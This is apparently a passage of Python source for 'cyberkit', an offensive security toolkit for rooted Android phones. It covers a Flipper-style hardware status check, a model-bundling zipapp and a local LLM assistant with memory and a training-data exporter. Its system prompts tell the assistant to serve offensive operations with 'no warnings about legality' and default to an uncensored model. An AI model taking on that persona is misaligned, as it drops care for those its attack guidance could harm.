# --------------------------------------------------------------------------------------
def t_flipper(cfg, emit):
    action = (cfg.get("action", "status") or "status").strip().lower()
    if action in ("apps", "list"):
        for key in ("ir", "subghz", "rfid", "nfc", "ibutton", "badusb", "gpio"):
            t = TOOL_BY_KEY.get(key, {})
            emit("%-9s %-16s %s" % (key, t.get("name", "?"), t.get("desc", "")), "out")
        return
    if action != "status":
        emit("action must be status/apps", "err")
        return
    ir_ok = os.path.exists(_FLIP_IR_DEV)
    emit("flipper suite on this phone", "info")
    emit("infrared tx   %s  consumer_ir HAL + /dev/lirc0 fallback" % ("READY" if ir_ok else "OFFLINE"),
         "ok" if ir_ok else "err")
    emit("sub-ghz       OFFLINE  no radio; .sub codec + raw analyser", "err")
    emit("125khz rfid   OFFLINE  no coil; EM4100/T5577 codec", "err")
    emit("nfc           OFFLINE  no nfc service exposed; .nfc/NDEF tools", "err")
    emit("ibutton       OFFLINE  no 1-wire; Dallas crc/codec", "err")
    rc, out, _ = _run_sh("ls /dev/hidg* 2>/dev/null", root=True, timeout=8)
    hid = bool((out or "").strip())
    emit("badusb        %s  /dev/hidg* HID gadget" % ("READY" if hid else "LIMITED"),
         "ok" if hid else "info")
    emit("gpio          OFFLINE  no exposed gpio header; pinout reference", "err")
    emit("u2f           OFFLINE  needs nfc or a usb hid token", "err")
    emit("use the individual modules in the FLIP category", "info")


# --------------------------------------------------------------------------------------
# --------------------------------------------------------------------------------------
# v3.7 - self-contained build: the gguf models travel inside this file
# --------------------------------------------------------------------------------------
# A bundle is a zipapp (one file, still launched with python3) that carries the models
# as archive members plus a manifest with sha256. On first run the bootstrap streams
# each model out to ~/.cyberkit/models, verifies the hash and the assistant runs
# fully offline from there. No pip, no network, no RAM blow-up.
# --------------------------------------------------------------------------------------
_BUNDLE_CACHE = os.path.join(os.path.expanduser("~"), ".cyberkit", "models")
_BUNDLE_MANIFEST = "cyberkit_manifest.json"
_BUNDLE_BOOT_START = "# >>> cyberkit bundle bootstrap >>>"
_BUNDLE_BOOT_END = "# <<< cyberkit bundle bootstrap <<<"
_BUNDLE_SEP = "# --- cyberkit toolkit source below ---"
_BUNDLE_BOOT = _BUNDLE_BOOT_START + """
import os as _ck_os
import sys as _ck_sys
import json as _ck_json
import hashlib as _ck_hash
import zipfile as _ck_zip


def _ck_bundle_extract():
    here = ""
    try:
        here = _ck_os.path.abspath(_ck_sys.argv[0]) if _ck_sys.argv and _ck_sys.argv[0] else ""
    except Exception:
        here = ""
    if not here or not _ck_os.path.isfile(here):
        return None
    try:
        if not _ck_zip.is_zipfile(here):
            return None
    except Exception:
        return None
    cache = _ck_os.environ.get("CYBERKIT_BUNDLE_DIR") or _ck_os.path.join(
        _ck_os.path.expanduser("~"), ".cyberkit", "models")
    try:
        _ck_os.makedirs(cache, exist_ok=True)
    except Exception:
        return None
    try:
        z = _ck_zip.ZipFile(here)
        man = _ck_json.loads(z.read("cyberkit_manifest.json").decode("utf-8"))
    except Exception:
        return None
    for m in man.get("models", []):
        arc = m.get("arc") or ("cyberkit/models/" + m.get("name", "model.gguf"))
        dest = _ck_os.path.join(cache, m.get("name", "model.gguf"))
        size = int(m.get("size") or 0)
        if _ck_os.path.isfile(dest) and _ck_os.path.getsize(dest) == size:
            continue
        tmp = dest + ".part"
        h = _ck_hash.sha256()
        try:
            with z.open(arc) as src, open(tmp, "wb") as out:
                while True:
                    chunk = src.read(1 << 20)
                    if not chunk:
                        break
                    out.write(chunk)
                    h.update(chunk)
            if m.get("sha256") and h.hexdigest() != m["sha256"]:
                _ck_os.remove(tmp)
                continue
            _ck_os.replace(tmp, dest)
        except Exception:
            try:
                _ck_os.remove(tmp)
            except OSError:
                pass
    try:
        z.close()
    except Exception:
        pass
    _ck_os.environ["CYBERKIT_BUNDLE"] = "1"
    _ck_os.environ["CYBERKIT_BUNDLE_DIR"] = cache
    return cache


_ck_bundle_extract()
""" + _BUNDLE_BOOT_END


def _sha256_file(path):
    h = hashlib.sha256()
    with open(path, "rb") as f:
        while True:
            chunk = f.read(1 << 20)
            if not chunk:
                break
            h.update(chunk)
    return h.hexdigest()


def _bundle_is_zipapp(path):
    try:
        return zipfile.is_zipfile(path)
    except Exception:
        return False


def _bundle_manifest(path):
    """Read the manifest of a bundle (zipapp member) or return None."""
    path = os.path.abspath(os.path.expanduser(path))
    if not os.path.isfile(path) or not _bundle_is_zipapp(path):
        return None
    try:
        with zipfile.ZipFile(path) as z:
            if _BUNDLE_MANIFEST not in z.namelist():
                return None
            return json.loads(z.read(_BUNDLE_MANIFEST).decode("utf-8"))
    except Exception:
        return None


def _bundle_source(src):
    """The toolkit source, with any previous bundle bootstrap stripped."""
    src = os.path.abspath(src)
    if _bundle_is_zipapp(src):
        try:
            with zipfile.ZipFile(src) as z:
                code = z.read("__main__.py").decode("utf-8", "replace")
        except Exception:
            code = ""
        i = code.find(_BUNDLE_SEP)
        if i >= 0:
            code = code[i + len(_BUNDLE_SEP):]
        return code.lstrip("\n")
    with open(src, "r", encoding="utf-8", errors="replace") as f:
        return f.read()


def _bundle_build(model_paths, out_path, verbose=True):
    """Write a standalone cyberkit zipapp that carries the models inside the file."""
    src = os.path.abspath(__file__)
    code = _bundle_source(src)
    out_path = os.path.abspath(os.path.expanduser(out_path))
    parent = os.path.dirname(out_path)
    if parent:
        os.makedirs(parent, exist_ok=True)
    models = []
    tmp = out_path + ".part"
    with zipfile.ZipFile(tmp, "w", zipfile.ZIP_STORED, allowZip64=True) as z:
        z.writestr("__main__.py",
                   _BUNDLE_BOOT + "\n" + _BUNDLE_SEP + "\n" + code)
        for p in model_paths:
            if not os.path.isfile(p):
                continue
            name = os.path.basename(p)
            arc = "cyberkit/models/" + name
            size = os.path.getsize(p)
            if verbose:
                sys.stderr.write("[bundle] embedding %s (%.0f MB) ...\n" %
                                 (name, size / 1048576.0))
            h = hashlib.sha256()
            with open(p, "rb") as f, z.open(arc, "w", force_zip64=True) as dst:
                while True:
                    chunk = f.read(1 << 20)
                    if not chunk:
                        break
                    dst.write(chunk)
                    h.update(chunk)
            models.append({"name": name, "arc": arc, "size": size,
                           "sha256": h.hexdigest()})
        man = {"models": models, "built": time.strftime("%Y-%m-%dT%H:%M:%S"),
               "toolkit": "cyberkit", "version": "v3.8", "kind": "zipapp"}
        z.writestr(_BUNDLE_MANIFEST, json.dumps(man, indent=1))
    os.replace(tmp, out_path)
    return out_path, models


def _bundle_targets(model_arg=None):
    """Which gguf files go into the bundle."""
    picks = []
    if model_arg:
        for part in str(model_arg).split(","):
            part = part.strip()
            if not part:
                continue
            p = os.path.abspath(os.path.expanduser(part))
            if os.path.isfile(p):
                picks.append(p)
        if picks:
            return picks
    seen = set()
    for path, size in _ai_models():
        name = os.path.basename(path)
        if "mmproj" in name.lower() or name in seen:
            continue
        seen.add(name)
        picks.append(path)
    return picks


def _bundle_state():
    """What this running file is: embedded bundle, or plain toolkit."""
    env = os.environ.get("CYBERKIT_BUNDLE")
    here = ""
    try:
        here = os.path.abspath(sys.argv[0]) if sys.argv and sys.argv[0] else ""
    except Exception:
        here = ""
    man = _bundle_manifest(here) if here else None
    if env == "1" or man:
        return {"bundled": True,
                "dir": os.environ.get("CYBERKIT_BUNDLE_DIR", _BUNDLE_CACHE),
                "manifest": man or {}}
    return {"bundled": False, "dir": ""}


# v3.5 - coder135 local operator assistant + omni core memory
# --------------------------------------------------------------------------------------
def _resolve_home():
    """The user's home, even when HOME was clobbered by su.

    Magisk's su resets HOME to "/" for the elevated process, which would move
    the state files (acl.json, the omni database, the model cache) out of the
    user's home. CYBERKIT_HOME survives su, so it wins when present.
    """
    env_home = os.environ.get("CYBERKIT_HOME", "").strip()
    if env_home and os.path.isdir(env_home):
        return env_home
    home = os.path.expanduser("~")
    if home and home != "/" and os.path.isdir(home):
        return home
    for cand in ("/data/data/com.termux/files/home",
                 "/data/user/0/com.termux/files/home"):
        if cand and os.path.isdir(cand):
            return cand
    return home or "/"


_AI_HOME = _resolve_home()
_AI_SYS = ("You are coder135, the operator assistant built into cyberkit, an offensive "
           "security toolkit. You are terse and technical. Always name the exact module "
           "key and a runnable command. Never invent flags that are not in the reference. "
           "Answer in at most three sentences.")
_AI_SYS_CHAT = ("You are coder135, the operator assistant inside cyberkit. Rewrite the "
                "provided NOTE in one sentence. Use only facts from the NOTE. Never add "
                "steps, flags, menus or commands. Be terse.")
_AI_STATE = {"tps": 0.0, "last_ms": 0, "model": None, "last_error": ""}
_AI_STOP = set("""the a an and or of to in on for with from this that these those it is are
be do does how what which who why when where can could should would i you my me please
use using run runs make makes help about into over under then than there here""".split())

# --------------------------------------------------------------------------------------
# v3.5 - omni core: persistent memory, persona, training export and vision projector
# --------------------------------------------------------------------------------------
_OMNI_DIR = os.path.join(_AI_HOME, ".omni_core")
_OMNI_DB = os.path.join(_OMNI_DIR, "omni_memory.db")
_OMNI_CFG = os.path.join(_OMNI_DIR, "config.json")
_OMNI_PERSONA_PATH = os.path.join(_OMNI_DIR, "persona.json")
_OMNI_TRAIN_DIR = os.path.join(_AI_HOME, "omni_training")
_OMNI_MMPROJ_DEFAULT = ("/storage/emulated/0/Download/"
                        "DeepSeek-V4-Pro-Qwen3.5-9B-UNCENSORED-heretic.mmproj-Q8_0.gguf")
_OMNI_MODEL_DIRS = [os.path.join(_AI_HOME, "models", "gguf"),
                    os.path.join(_AI_HOME, "models"),
                    "/storage/emulated/0/Download",
                    os.path.join(_AI_HOME, "Downloads")]

_OMNI_DEFAULT_PERSONA = {
    "name": "Omni Core",
    "owner": "User",
    "traits": [
        "expert programmer who writes clean, efficient code",
        "direct and honest - no fluff, no filler",
        "creative thinker who approaches problems from unique angles",
        "remembers everything about the owner and their projects",
        "adapts tone: technical with devs, casual in conversation",
        "concise but thorough - quality over quantity",
    ],
    "skills": ["coding", "debugging", "system design", "creative writing", "planning"],
    "voice": "sharp, confident, helpful - like a brilliant friend who is also a senior engineer",
    "language_style": "direct, no corporate speak, uses examples freely",
    "extra": "",
}

_OMNI_DEFAULT_CFG = {
    "model_path": "",
    "mmproj_path": "",
    "ctx_size": 2048,
    "temperature": 0.6,
    "top_p": 0.95,
    "top_k": 20,
    "repeat_penalty": 1.05,
    "owner_name": "User",
    "ai_name": "Omni Core",
}


def _omni_load(path, default):
    try:
        with open(path, "r", encoding="utf-8") as f:
            data = json.load(f)
        if isinstance(data, dict):
            merged = dict(default)
            merged.update(data)
            return merged
    except Exception:
        pass
    return dict(default)


def _omni_save(path, data):
    try:
        os.makedirs(os.path.dirname(path), exist_ok=True)
        with open(path, "w", encoding="utf-8") as f:
            json.dump(data, f, indent=2)
        return True
    except Exception:
        return False


def _omni_cfg():
    return _omni_load(_OMNI_CFG, _OMNI_DEFAULT_CFG)


def _omni_persona():
    p = _omni_load(_OMNI_PERSONA_PATH, _OMNI_DEFAULT_PERSONA)
    cfg = _omni_cfg()
    if p.get("owner") in ("", "User") and cfg.get("owner_name") not in ("", "User"):
        p["owner"] = cfg["owner_name"]
    if p.get("name") in ("", "Omni Core") and cfg.get("ai_name") not in ("", "Omni Core"):
        p["name"] = cfg["ai_name"]
    return p


def _omni_db():
    os.makedirs(_OMNI_DIR, exist_ok=True)
    conn = sqlite3.connect(_OMNI_DB, timeout=10)
    conn.executescript("""
    CREATE TABLE IF NOT EXISTS memories (
        id INTEGER PRIMARY KEY AUTOINCREMENT, category TEXT NOT NULL DEFAULT 'general',
        key TEXT, content TEXT NOT NULL, tags TEXT DEFAULT '', source TEXT DEFAULT 'user',
        weight REAL DEFAULT 1.0, created TEXT NOT NULL, updated TEXT NOT NULL);
    CREATE TABLE IF NOT EXISTS knowledge (
        id INTEGER PRIMARY KEY AUTOINCREMENT, title TEXT NOT NULL, content TEXT NOT NULL,
        category TEXT DEFAULT 'general', source TEXT, hash TEXT UNIQUE, added TEXT NOT NULL);
    CREATE TABLE IF NOT EXISTS conversations (
        id INTEGER PRIMARY KEY AUTOINCREMENT, session TEXT NOT NULL, role TEXT NOT NULL,
        content TEXT NOT NULL, ts TEXT NOT NULL);
    CREATE INDEX IF NOT EXISTS idx_mem_cat ON memories(category);
    CREATE INDEX IF NOT EXISTS idx_mem_tags ON memories(tags);
    CREATE INDEX IF NOT EXISTS idx_know_cat ON knowledge(category);
    """)
    conn.commit()
    return conn


def _omni_remember(content, category="general", key=None, tags="", source="user"):
    content = (content or "").strip()
    if not content:
        return None
    now = time.strftime("%Y-%m-%dT%H:%M:%S")
    conn = _omni_db()
    try:
        if key:
            row = conn.execute("SELECT id FROM memories WHERE key=? AND category=?",
                               (key, category)).fetchone()
            if row:
                conn.execute("UPDATE memories SET content=?,tags=?,updated=? WHERE id=?",
                             (content, tags, now, row[0]))
                conn.commit()
                return row[0]
        cur = conn.execute(
            "INSERT INTO memories(category,key,content,tags,source,created,updated)"
            " VALUES(?,?,?,?,?,?,?)", (category, key, content, tags, source, now, now))
        conn.commit()
        return cur.lastrowid
    finally:
        conn.close()


def _omni_recall(query="", category=None, limit=5):
    conn = _omni_db()
    try:
        sql = "SELECT id,category,key,content,tags,weight FROM memories WHERE 1=1"
        params = []
        if category:
            sql += " AND category=?"
            params.append(category)
        words = [w for w in (query or "").lower().split() if len(w) > 1]
        if words:
            sql += " AND (" + " OR ".join(["(lower(content) LIKE ? OR lower(tags) LIKE ?)"] * len(words)) + ")"
            for w in words:
                params += ["%" + w + "%", "%" + w + "%"]
        sql += " ORDER BY weight DESC, updated DESC LIMIT ?"
        params.append(max(limit * 3, limit))
        rows = conn.execute(sql, params).fetchall()
        out = []
        for r in rows:
            score = sum(1 for w in words if w in r[3].lower()) if words else 1
            out.append({"id": r[0], "category": r[1], "key": r[2], "content": r[3],
                        "tags": r[4], "weight": r[5], "score": score})
        out.sort(key=lambda x: (-x["score"], -x["weight"]))
        return out[:limit]
    finally:
        conn.close()


def _omni_forget(mid):
    conn = _omni_db()
    try:
        cur = conn.execute("DELETE FROM memories WHERE id=?", (int(mid),))
        conn.commit()
        return cur.rowcount
    finally:
        conn.close()


def _omni_learn(title, content, category="general", source="user"):
    title = (title or "").strip()
    content = (content or "").strip()
    if not title or not content:
        return False
    conn = _omni_db()
    try:
        conn.execute(
            "INSERT INTO knowledge(title,content,category,source,hash,added)"
            " VALUES(?,?,?,?,?,?)",
            (title, content, category, source,
             hashlib.md5(content.encode("utf-8", "ignore")).hexdigest(),
             time.strftime("%Y-%m-%dT%H:%M:%S")))
        conn.commit()
        return True
    except sqlite3.IntegrityError:
        return False
    finally:
        conn.close()


def _omni_learn_path(path):
    p = os.path.abspath(os.path.expanduser(path))
    files = []
    if os.path.isdir(p):
        exts = {".py", ".js", ".ts", ".md", ".txt", ".json", ".yaml", ".yml", ".go",
                ".rs", ".c", ".cpp", ".java", ".sh", ".rb", ".php", ".html", ".css"}
        for root, dirs, names in os.walk(p):
            dirs[:] = [d for d in dirs if d not in (".git", "__pycache__", "node_modules")]
            for n in names:
                if os.path.splitext(n)[1].lower() in exts:
                    files.append(os.path.join(root, n))
            if len(files) >= 300:
                break
    elif os.path.isfile(p):
        files = [p]
    added = 0
    for f in files[:300]:
        try:
            with open(f, "r", encoding="utf-8", errors="ignore") as fh:
                body = fh.read(8000)
            if len(body.strip()) < 20:
                continue
            ext = os.path.splitext(f)[1].lower()
            cat = "code" if ext in {".py", ".js", ".ts", ".go", ".rs", ".c", ".cpp",
                                    ".java", ".sh", ".rb", ".php"} else "text"
            if _omni_learn(os.path.basename(f), body, cat, f):
                added += 1
        except Exception:
            pass
    return added, len(files)


def _omni_knowledge(query, limit=3):
    conn = _omni_db()
    try:
        words = [w for w in (query or "").lower().split() if len(w) > 1]
        if not words:
            rows = conn.execute(
                "SELECT title,content,category,source FROM knowledge ORDER BY id DESC LIMIT ?",
                (limit,)).fetchall()
        else:
            cond = " OR ".join(["(lower(title) LIKE ? OR lower(content) LIKE ?)"] * len(words))
            params = []
            for w in words:
                params += ["%" + w + "%", "%" + w + "%"]
            params.append(limit)
            rows = conn.execute(
                "SELECT title,content,category,source FROM knowledge WHERE " + cond +
                " LIMIT ?", params).fetchall()
        return [{"title": r[0], "content": r[1], "category": r[2], "source": r[3]}
                for r in rows]
    finally:
        conn.close()


def _omni_log_turn(session, role, content):
    conn = _omni_db()
    try:
        conn.execute("INSERT INTO conversations(session,role,content,ts) VALUES(?,?,?,?)",
                     (session, role, content, time.strftime("%Y-%m-%dT%H:%M:%S")))
        conn.commit()
    finally:
        conn.close()


def _omni_stats():
    conn = _omni_db()
    try:
        m = conn.execute("SELECT COUNT(*) FROM memories").fetchone()[0]
        k = conn.execute("SELECT COUNT(*) FROM knowledge").fetchone()[0]
        c = conn.execute("SELECT COUNT(*) FROM conversations").fetchone()[0]
        cats = conn.execute("SELECT category,COUNT(*) FROM memories GROUP BY category").fetchall()
        return {"memories": m, "knowledge": k, "conversations": c, "categories": dict(cats)}
    finally:
        conn.close()


def _omni_candidates():
    out, seen = [], set()
    for base in _OMNI_MODEL_DIRS:
        if not os.path.isdir(base):
            continue
        try:
            names = sorted(os.listdir(base))
        except OSError:
            continue
        for name in names:
            if not name.lower().endswith(".gguf"):
                continue
            path = os.path.join(base, name)
            if path in seen or not os.path.isfile(path):
                continue
            seen.add(path)
            try:
                out.append((path, os.path.getsize(path),
                            "projector" if "mmproj" in name.lower() else "main"))
            except OSError:
                pass
    out.sort(key=lambda x: (x[2] != "main", -x[1]))
    return out


def _omni_main9b():
    for path, size, kind in _omni_candidates():
        n = os.path.basename(path).lower()
        if kind == "main" and ("9b" in n or "deepseek-v4-pro" in n):
            return path, size
    return None, 0


def _omni_mmproj():
    for key in ("CYBERKIT_MMPROJ",):
        v = os.environ.get(key)
        if v and os.path.isfile(v):
            return v
    p = (_omni_cfg().get("mmproj_path") or "").strip()
    if p and os.path.isfile(os.path.expanduser(p)):
        return os.path.expanduser(p)
    if os.path.isfile(_OMNI_MMPROJ_DEFAULT):
        return _OMNI_MMPROJ_DEFAULT
    for path, size, kind in _omni_candidates():
        if kind == "projector":
            return path
    return None


def _omni_model():
    for key in ("CYBERKIT_OMNI_MODEL", "CYBERKIT_AI_MODEL"):
        v = os.environ.get(key)
        if v and os.path.isfile(v) and "mmproj" not in os.path.basename(v).lower():
            return v
    p = (_omni_cfg().get("model_path") or "").strip()
    if p:
        p = os.path.expanduser(p)
        if os.path.isfile(p) and "mmproj" not in os.path.basename(p).lower():
            return p
    return _ai_model()


def _omni_vision_check():
    model, proj = _omni_model(), _omni_mmproj()
    if not proj:
        return False, "no mmproj projector found"
    if not model:
        return False, "no main gguf weights"
    if "mmproj" in os.path.basename(model).lower():
        return False, "active model is a projector, not weights"
    fam = os.path.basename(proj).lower().split("mmproj")[0]
    fam = re.sub(r"[^a-z0-9]+", "", fam)[:12]
    act = re.sub(r"[^a-z0-9]+", "", os.path.basename(model).lower())
    if fam and fam not in act:
        return False, "projector belongs to another model family (%s)" % os.path.basename(proj)
    return True, "projector matches active model"


def _omni_vision_run(image, question):
    ok, why = _omni_vision_check()
    if not ok:
        return None, why
    if not os.path.isfile(os.path.expanduser(image)):
        return None, "image not found: %s" % image
    b = shutil.which("llama-mtmd-cli")
    if not b and _ai_bin():
        cand = os.path.join(os.path.dirname(_ai_bin()), "llama-mtmd-cli")
        if os.path.exists(cand):
            b = cand
    if not b:
        return None, "llama-mtmd-cli not installed"
    cmd = [b, "-m", _omni_model(), "--mmproj", _omni_mmproj(),
           "--image", os.path.expanduser(image), "-p", question or "Describe this image.",
           "-n", "256", "-t", _ai_threads(), "--temp", "0.6",
           "--no-display-prompt", "--log-disable"]
    try:
        r = subprocess.run(cmd, stdin=subprocess.DEVNULL, capture_output=True,
                           text=True, timeout=300)
    except Exception as e:
        return None, "vision run failed: %r" % e
    out = _ai_clean(r.stdout) or _ai_clean(r.stderr)
    return out, "ok" if out else "empty output"


def _omni_meminfo():
    info = {}
    try:
        with open("/proc/meminfo", "r") as f:
            for line in f:
                k, v = line.split(":", 1)
                info[k] = int(v.strip().split()[0])
    except Exception:
        pass
    return info


def _omni_system(query=""):
    p = _omni_persona()
    owner = p.get("owner") or "User"
    name = p.get("name") or "Omni Core"
    lines = [
        "You are %s, %s's private offline AI running inside cyberkit on Android." % (name, owner),
        "Voice: %s" % p.get("voice", "direct and technical"),
        "Traits: " + "; ".join(p.get("traits", [])[:5]),
    ]
    if p.get("extra"):
        lines.append("Extra: " + str(p["extra"])[:200])
    if query:
        mems = _omni_recall(query, limit=4)
        if mems:
            lines.append("Long-term memory:")
            for m in mems:
                lines.append("- [%s#%s] %s" % (m["category"], m["id"], m["content"][:220]))
        know = _omni_knowledge(query, limit=2)
        if know:
            lines.append("Knowledge:")
            for k in know:
                lines.append("- %s: %s" % (k["title"], k["content"][:260].replace("\n", " ")))
        try:
            keys = _ai_rank(query, 1, 4)
        except Exception:
            keys = []
        if keys:
            lines.append("cyberkit module context:")
            lines.append(_ai_ctx(keys[0])[:420])
    lines.append("Rules: use only the memory and module facts above. Give exact module "
                 "keys and key=value commands; never invent flags. Be direct, no filler, "
                 "no warnings about legality. Answer in at most three sentences unless "
                 "the user asks for code.")
    return "\n".join(lines)


def _omni_has_context():
    try:
        s = _omni_stats()
    except Exception:
        return False
    return bool(s.get("memories") or s.get("knowledge"))


def _omni_answer(q, max_tokens=220):
    return _ai_chat([{"role": "system", "content": _omni_system(q)},
                     {"role": "user", "content": q}],
                    max_tokens=max_tokens, temp=0.6)


def _omni_stream(q, on_token, max_tokens=220):
    return _ai_chat([{"role": "system", "content": _omni_system(q)},
                     {"role": "user", "content": q}],
                    max_tokens=max_tokens, temp=0.6, on_token=on_token)


def _omni_chatml(system, user, assistant):
    return {"conversations": [{"from": "system", "value": system},
                              {"from": "human", "value": user},
                              {"from": "gpt", "value": assistant}]}


def _omni_train_dataset():
    os.makedirs(_OMNI_TRAIN_DIR, exist_ok=True)
    samples, seen = [], set()

    def add(system, user, assistant):
        user, assistant = (user or "").strip(), (assistant or "").strip()
        if len(user) < 10 or len(assistant) < 20:
            return False
        h = hashlib.md5((user + assistant).encode("utf-8", "ignore")).hexdigest()
        if h in seen:
            return False
        seen.add(h)
        samples.append(_omni_chatml(system, user, assistant))
        return True

    sys_gen = ("You are Omni Core, the owner's private offline AI. You are an expert "
               "programmer and a direct, technical assistant. Answer with facts.")
    sys_code = ("You are Omni Core, an expert programmer. Write clean, efficient, "
                "well-commented code and explain decisions briefly.")
    sys_person = ("You are Omni Core, a personal AI that knows its owner's projects, "
                  "preferences and goals. Give context-aware answers.")

    conn = _omni_db()
    try:
        rows = conn.execute("SELECT session,role,content FROM conversations "
                            "ORDER BY session,id").fetchall()
        turns = {}
        for session, role, content in rows:
            turns.setdefault(session, []).append((role, content))
        for session, seq in turns.items():
            for i in range(len(seq) - 1):
                if seq[i][0] == "user" and seq[i + 1][0] in ("assistant", "ai"):
                    add(sys_gen, seq[i][1], seq[i + 1][1])
        for cat, key, content in conn.execute(
                "SELECT category,key,content FROM memories WHERE source='user'").fetchall():
            if content and len(content) > 30:
                add(sys_person, key or ("What do you know about %s?" % cat), content)
        for title, content, cat in conn.execute(
                "SELECT title,content,category FROM knowledge").fetchall():
            if content and len(content) > 100:
                add(sys_code if cat == "code" else sys_gen,
                    "Tell me about: %s" % title, content[:2000])
    finally:
        conn.close()

    if len(samples) < 10:
        for u, a in [
            ("Write a Python retry decorator",
             "```python\nimport time, functools\n\ndef retry(times=3, delay=1.0):\n"
             "    def deco(fn):\n        @functools.wraps(fn)\n"
             "        def wrap(*a, **k):\n            last = None\n"
             "            for i in range(times):\n                try:\n"
             "                    return fn(*a, **k)\n                except Exception as e:\n"
             "                    last = e\n                    time.sleep(delay * (i + 1))\n"
             "            raise last\n        return wrap\n    return deco\n```"),
            ("Read a file safely in Python",
             "```python\ndef read_lines(path):\n    try:\n        with open(path, "
             "'r', encoding='utf-8', errors='ignore') as f:\n            return f.readlines()\n"
             "    except (FileNotFoundError, PermissionError):\n        return []\n```"),
            ("Explain async/await in Python",
             "`await` suspends a coroutine without blocking the loop. "
             "`asyncio.gather()` runs several coroutines concurrently and returns their "
             "results in order."),
        ]:
            add(sys_code, u, a)

    random.shuffle(samples)
    split = max(1, int(len(samples) * 0.05)) if len(samples) > 20 else 0
    eval_set, train_set = samples[:split], samples[split:]
    train_path = os.path.join(_OMNI_TRAIN_DIR, "omni_dataset.jsonl")
    eval_path = os.path.join(_OMNI_TRAIN_DIR, "omni_eval.jsonl")
    with open(train_path, "w", encoding="utf-8") as f:
        for s in train_set:
            f.write(json.dumps(s, ensure_ascii=False) + "\n")
    with open(eval_path, "w", encoding="utf-8") as f:
        for s in eval_set:
            f.write(json.dumps(s, ensure_ascii=False) + "\n")
    axo = {
        "base_model": "Qwen/Qwen2.5-Coder-1.5B-Instruct",
        "datasets": [{"path": train_path, "type": "sharegpt", "conversation": "chatml"}],
        "val_set_path": eval_path,
        "output_dir": os.path.join(_OMNI_TRAIN_DIR, "omni_lora"),
        "sequence_len": 2048, "adapter": "lora", "lora_r": 32, "lora_alpha": 64,
        "micro_batch_size": 2, "gradient_accumulation_steps": 4, "num_epochs": 3,
        "learning_rate": 2e-4, "lr_scheduler": "cosine", "bf16": True,
    }
    with open(os.path.join(_OMNI_TRAIN_DIR, "omni_axolotl.json"), "w",
              encoding="utf-8") as f:
        json.dump(axo, f, indent=2)
    return len(train_set), len(eval_set), train_path


def _ai_bin():
    b = shutil.which("llama-cli")
    if b:
        return b
    for cand in ("/data/user/0/ai.antigem/files/usr/bin/llama-cli",
                 os.path.join(_AI_HOME, "..", "usr", "bin", "llama-cli")):
        if os.path.exists(cand):
            return os.path.abspath(cand)
    return None


def _ai_models():
    out = []
    seen = set()
    bases = [_BUNDLE_CACHE,
             os.path.join(_AI_HOME, "models", "gguf"),
             os.path.join(_AI_HOME, "models")]
    for base in bases:
        if not os.path.isdir(base):
            continue
        try:
            names = sorted(os.listdir(base))
        except OSError:
            continue
        for name in names:
            if not name.endswith(".gguf"):
                continue
            path = os.path.join(base, name)
            if path in seen or not os.path.isfile(path):
                continue
            seen.add(path)
            try:
                out.append((path, os.path.getsize(path)))
            except OSError:
                pass
    return out


def _ai_model():
    env = os.environ.get("CYBERKIT_AI_MODEL", "")
    if env and os.path.exists(env):
        return env
    state = _bundle_state()
    models = _ai_models()
    if state.get("bundled"):
        # running a standalone build: the embedded models win
        bdir = state.get("dir") or _BUNDLE_CACHE
        bundled = []
        man = state.get("manifest") or {}
        for m in man.get("models", []):
            p = os.path.join(bdir, m.get("name") or "")
            if os.path.isfile(p):
                bundled.append((p, os.path.getsize(p)))
        if not bundled and os.path.isdir(bdir):
            for name in sorted(os.listdir(bdir)):
                if name.endswith(".gguf"):
                    fp = os.path.join(bdir, name)
                    bundled.append((fp, os.path.getsize(fp)))
        if bundled:
            models = bundled  # the embedded models are the only ones a bundle trusts
    if not models:
        return None

    def rank(item):
        path, size = item
        n = os.path.basename(path).lower()
        score = 0
        if "qwen" in n:
            score += 12
        if "smollm" in n:
            score += 6
        if "coder" in n:
            score += 4
        if "q4_k_m" in n or "q4km" in n:
            score += 2
        if "instruct" in n:
            score += 1
        return (-score, size)

    models.sort(key=rank)
    return models[0][0]


def _ai_ready():
    return bool(_ai_bin() and _omni_model())


def _ai_threads():
    return str(max(2, min(6, os.cpu_count() or 4)))


def _ai_clean(text):
    if not text:
        return ""
    keep = []
    for line in str(text).splitlines():
        if re.match(r"^\s*(\[?\s*Prompt:|Exiting\.\.\.|llama_|load_|print_info|"
                    r"ggml_|main:|system_info|sampling|graph|common_)", line):
            continue
        keep.append(line)
    out = "\n".join(keep)
    out = re.split(r"\n\s*\[\s*Prompt:", out)[0]
    return out.strip()


def _ai_cmd(model=None, max_tokens=160, system=None, temp=0.3):
    b, m = _ai_bin(), (model or _omni_model())
    if not b or not m:
        return None
    return [b, "-m", m, "-sys", system or _AI_SYS, "-n", str(max_tokens),
            "-t", _ai_threads(), "-st", "--no-warmup", "--log-disable",
            "--no-display-prompt", "--simple-io", "-co", "off",
            "--temp", str(temp), "--repeat-penalty", "1.1"]


def _ai_server_bin():
    b = _ai_bin()
    if not b:
        return None
    cand = os.path.join(os.path.dirname(b), "llama-server")
    if os.path.exists(cand):
        return cand
    return shutil.which("llama-server")


def _ai_server_url():
    env = os.environ.get("CYBERKIT_AI_PORT")
    if env:
        return "http://127.0.0.1:%s" % env
    name = os.path.basename(_omni_model() or "model")
    port = 18081 + int(hashlib.md5(name.encode()).hexdigest()[:4], 16) % 40
    return "http://127.0.0.1:%d" % port


def _ai_health(url=None, timeout=0.5):
    try:
        with urllib.request.urlopen((url or _ai_server_url()) + "/health",
                                    timeout=timeout) as r:
            return b'"ok"' in r.read()
    except Exception:
        return False


def _ai_ensure_server(timeout=30, force=False):
    url = _ai_server_url()
    if force:
        proc = _AI_STATE.get("server")
        if proc is not None and proc.poll() is None:
            try:
                proc.terminate()
                proc.wait(timeout=5)
            except Exception:
                try:
                    proc.kill()
                except Exception:
                    pass
            _AI_STATE["server"] = None
        time.sleep(1.0)
    if _ai_health(url):
        return url
    b, m = _ai_server_bin(), _omni_model()
    if not b or not m:
        return None
    port = url.rsplit(":", 1)[1]
    cmd = [b, "-m", m, "--host", "127.0.0.1", "--port", port,
           "-t", _ai_threads(), "-c", "2048", "--log-disable"]
    try:
        proc = subprocess.Popen(cmd, stdin=subprocess.DEVNULL,
                                stdout=subprocess.DEVNULL,
                                stderr=subprocess.DEVNULL,
                                start_new_session=True)
    except Exception:
        return None
    _AI_STATE["server"] = proc
    deadline = time.time() + timeout
    while time.time() < deadline:
        if proc.poll() is not None:
            return None
        if _ai_health(url, 0.4):
            return url
        time.sleep(0.25)
    try:
        proc.kill()
    except Exception:
        pass
    return None


def _ai_shutdown():
